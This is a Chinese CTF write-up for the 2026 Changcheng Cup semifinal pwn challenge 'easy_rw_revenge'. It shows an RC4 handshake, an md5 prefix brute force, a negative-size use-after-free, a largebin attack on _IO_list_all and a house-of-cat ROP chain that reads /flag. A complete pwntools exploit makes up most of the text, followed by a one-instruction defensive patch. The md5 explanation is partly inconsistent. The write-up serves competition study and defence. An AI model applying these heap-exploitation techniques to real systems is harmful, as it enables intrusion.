---
赛事: 第三届「长城杯」网数智安全大赛（防护赛）半决赛
年份: 2026
阶段: 半决赛
题目: easy_rw_revenge
方向: Pwn（RC4 通信层 · 负数 size 绕过 · largebin attack · _IO_list_all · house of cat ORW）
来源:
  - 先知社区 hellor《2026 CISCN&长城杯半决赛 AWDP-PWN》2026-04-02
  - https://xz.aliyun.com/news/91900
  - https://github.com/CTF-Archives/2025-CCB-CISCN-Semis（附件 easy_rw_revenge.zip）
抓取时间: 2026-12-13
完整度: 完整（含 RC4 前端脚本、md5 爆破、完整 exp 与补丁指令）
---

# easy_rw_revenge

- 方向：Pwn（AWDP 攻击题）
- 附件：`easy_rw_revenge.zip`（`pwn1` 后端 + `libc.so.6`；前端独立）
- 附件网盘：<https://pan.quark.cn/s/ed26974c74d5>
- 作者环境：`remote("localhost", 9999)`

## 第一关：RC4 通信加密

和初赛同名题同构，有个前端（proxy），必须过 RC4 才能和后端通信。作者的思路是**直接用本机 libc 复现 key 生成**：

```python
clibc = cdll.LoadLibrary("./libc.so.6")
clibc.srand(int(time.time()))          # 种子 = 当前时间戳
key = []
for i in range(0x20):
    key.append(clibc.rand() & 0xff)    # 32 次 rand 取低字节
key = bytes(key)
```

明文握手串：`content = b"#welcome!_c1sCn_2026"`，RC4 加密后按报文格式发出：

```python
def tel(choose, size):
    return p32(choose) + p64(0) + p32(size)

def login(data):
    pay = tel(0xFFFF2525, len(data)) + data
    s(pay)
```

`choose = 0xFFFF2525` 是登录命令号。成功后 `p.recv(0x20)` 拿到 32 字节 **cookie**。

## 第二关：后端 md5 爆破

后端还要求一个从 md5 反推的路径前缀。目标是 md5 前 6 位 `644000`，实际目标值是 `0x7C994FE632004064` —— **第三字节是 `\0`**，所以只需要爆前 3 位：

```python
import itertools, hashlib, string
chrs = string.ascii_letters
for i in itertools.product(chrs, repeat=8):
    data = ''.join(i)
    if hashlib.md5(data.encode()).hexdigest()[:6] == "644000":
        print(data); break
```

> 注意：作者贴的爆破循环是 `repeat=8`（见"存疑"一节），实际得到的结果是 **`aaabUYkl`**（8 位），所以 `repeat=8` 才是对的，`repeat=3` 是笔误/排版错位。爆破出来的串直接拼成后端资源前缀：

```python
start = b"rtsp://aaabUYkl/"
```

之后每个请求：

```python
pay = cookie + start + b'{' + ':'.join([cmd, size, idx]) + b':' + content + b'}'
pay = p32(0x7F687985) + p64(0) + p32(len(pay)) + pay
```

命令字：`add` / `edit` / `delete` / `show`。

## 漏洞点

> 这里看似 free 后会把原先值覆盖，但是由于 `size` 是 `int` 类型，导致可以**负数绕过大小限制**，`malloc` 失败后程序不会中止，原先的 heap 地址也没有覆盖，这样就会导致 UAF 漏洞；由于只有 `0x500` 大小以上的堆块可以 UAF，因此通过 **largebin attack** 覆盖 `_IO_list_all` 打 **house of cat** 的 ORW。

利用手法拆开：

1. `add(idx, -1)` → `size` 为负，`malloc(负数)` 返回 NULL；程序不做失败检查，直接把"新指针"（NULL 或旧值）写回数组，而**旧堆块仍被 free 但仍可访问** → UAF；
2. 因为只有 ≥ `0x500` 的块能进这条路径，凑齐 `0x510` 的 4 个块后可以做 **largebin attack**；
3. largebin attack 把 `_IO_list_all` 改成指向伪造的 `_IO_FILE_plus`；
4. **house of cat**：`setcontext+0x3d` 走 `_IO_wfile_jumps+0x30`，借 `rdx` 已指向伪造数据区，直接起 ROP；
5. ORW 用 **openat(257)**（作者特意用 openat 而非 open）→ `read` → `write`。

## 完整 exp（作者原文）

```python
#!/usr/bin/python3
from pwn import *

context(log_level="debug", os="linux", arch="amd64")

pr = lambda x: success('\x1b[01;38;5;214m' + hex(x) + '\x1b[0m')
sl = lambda x: p.sendline(x)
s  = lambda x: p.send(x)
rt = lambda x: p.recvuntil(x)
ru = lambda x: u64(p.recv(x).ljust(8, b'\x00'))
ri = lambda x: int(p.recv(x), 16)
it = lambda: p.interactive()

file_name = './pwn1'
ip, port = "localhost", 9999
p = remote(ip, port)
elf = ELF(file_name)
libc = ELF("./libc.so.6")

cookie = b'\xe8\xb0\xcd\xc9\xdd\x1e\xb4\xf3X\xcd\xa7\x16\x9c]M\xfb\x80\n\x04\xacI\xc3A^Y\x0b\x0cRj\xc3\x0b\xdc'

start = b"rtsp://aaabUYkl/"


def restart():
    global p
    p.close()
    p = remote(ip, port)


def tel(command, size, idx, content):
    pay = cookie + start + b'{' + ':'.join([command, str(size), str(idx)]).encode() + b':' + content + b'}'
    return p32(0x7F687985) + p64(0) + p32(len(pay)) + pay


def add(idx, size, content=b''):
    s(tel("add", size, idx, content))
    restart()


def edit(idx, content):
    s(tel("edit", idx, 0, content))
    restart()


def free(idx):
    s(tel("delete", idx, 0, b''))
    restart()


def show(idx):
    s(tel("show", idx, 0, b''))


def free2(idx):
    s(tel("add", -1, idx, b''))
    restart()


# ---- 铺 4 个 0x510 ----
add(0, 0x510)
add(1, 0x510)
add(2, 0x510)
add(3, 0x510)

free2(0)      # 负数 size 触发 UAF
free2(2)

show(0)
libc.address = ru(6) - 0x21ace0
pr(libc.address)
restart()

show(2)
heap = ru(6)
pr(heap)
restart()

free(1)
free(3)

large_size    = 0x540
small_size    = 0x530
su_large_size = 0x700

rax     = next(libc.search(asm("pop rax;ret")))
rdi     = next(libc.search(asm("pop rdi;ret")))
rsi     = next(libc.search(asm("pop rsi;ret")))
rdx     = next(libc.search(asm("pop rdx;pop r12;ret")))
syscall = next(libc.search(asm("syscall;ret")))

# ROP 数据区（也就是 house of cat 里 rdx 指向的地方）
heap_addr = heap + 0x560
pay = flat({
    0x0:   heap_addr + 0xb0,
    0x8:   b'/flag\x00\x00\0',
    0xa0:  heap_addr + 0xb0,     # rsp
    0xa8:  rax,                  # rip
}, filler=p64(heap))             # 其余填充必须是合法地址，否则 setcontext 阶段报错

pay = pay.ljust(0xb0, b'\x00')

addr  = heap_addr + 0x8      # '/flag' 字符串地址
addr2 = heap_addr + 0x10     # 读回来的 buf

# openat(AT_FDCWD=-0x64, "/flag", 0)
pay += flat(rax, 257, rdi, -0x64, rsi, addr, rdx, 0, 0, syscall)
# read(5, addr2, 0x30)
pay += flat(rax, 0, rdi, 5, rsi, addr2, rdx, 0x30, 0, syscall)
# write(4, addr2, 0x30)
pay += flat(rax, 1, rdi, 4, rsi, addr2, rdx, 0x30, 0, syscall)

add(4, large_size)
add(1, 0x400, pay)

fake_addr = heap + 0xa90 - 0x130      # 伪造 _IO_FILE_plus 自身的地址

pay2 = flat({
    0x20: p64(libc.sym["setcontext"] + 0x3d),          # call
    0x38: p64(1),                                     # wide->data->write_base 与 mode
    0x40: p64(heap_addr),                             # wide->data->write_ptr 与 rdx
    0x78: p64(fake_addr + 0x50),                      # _lock，可写且 == 0
    0x90: p64(fake_addr + 0x30),                      # wide_data
    0xb0: p64(1),                                     # mode
    0xc8: p64(libc.sym["_IO_wfile_jumps"] + 0x30),
    0x100: p64(fake_addr + 0x18),                     # rax
}, filler=b'\0')

add(5, small_size, pay2)
free2(4)
add(3, su_large_size)

free(5)

IO_list_all = libc.sym["_IO_list_all"]

# largebin attack：把 _IO_list_all 指到伪造结构
edit(4, flat(0, libc.address + 0x21b120, 0, IO_list_all - 0x20))

add(9, su_large_size)

s(tel("delete", 0x10, 0, b''))    # 触发 flush => house of cat
it()
```

关键偏移：`libc.address = leak - 0x21ace0`（`_IO_2_1_stdout_` 附近泄出）、`libc.address + 0x21b120`（largebin attack 用的 `main_arena` 侧地址）、house of cat 入口 `setcontext+0x3d` / `_IO_wfile_jumps+0x30`。

## 防御（AWDP 防守分）

一句话补丁：

```asm
jg      short loc_18A7     ; 有符号比较
```
改成
```asm
jnb     short loc_18A7     ; 无符号比较
```

把负数 `size` 拒之门外 —— 因为 `size` 是 `int`，有符号比较会放行 `-1`（`< 上限`），改无符号后 `-1` 变成巨大正数，超限被拦。

## 存疑

- 作者的 md5 爆破代码写的是 `itertools.product(chrs, repeat=8)`，注释却说"只需爆破三位"，而结果 `aaabUYkl` 是 8 位字母。**以实际结果 `aaabUYkl` 为准**，`repeat=8` 是能跑通的写法（`repeat=3` 只能覆盖 3 个字符，得不到 8 位串）。
- `cookie` 是作者环境拿到的固定值，换了实例/时间需要重新走 RC4 登录。

## 参考

- 先知社区 hellor《2026 CISCN&长城杯半决赛 AWDP-PWN》<https://xz.aliyun.com/news/91900>
- 附件网盘 <https://pan.quark.cn/s/ed26974c74d5>
- 原仓库 <https://github.com/CTF-Archives/2025-CCB-CISCN-Semis>
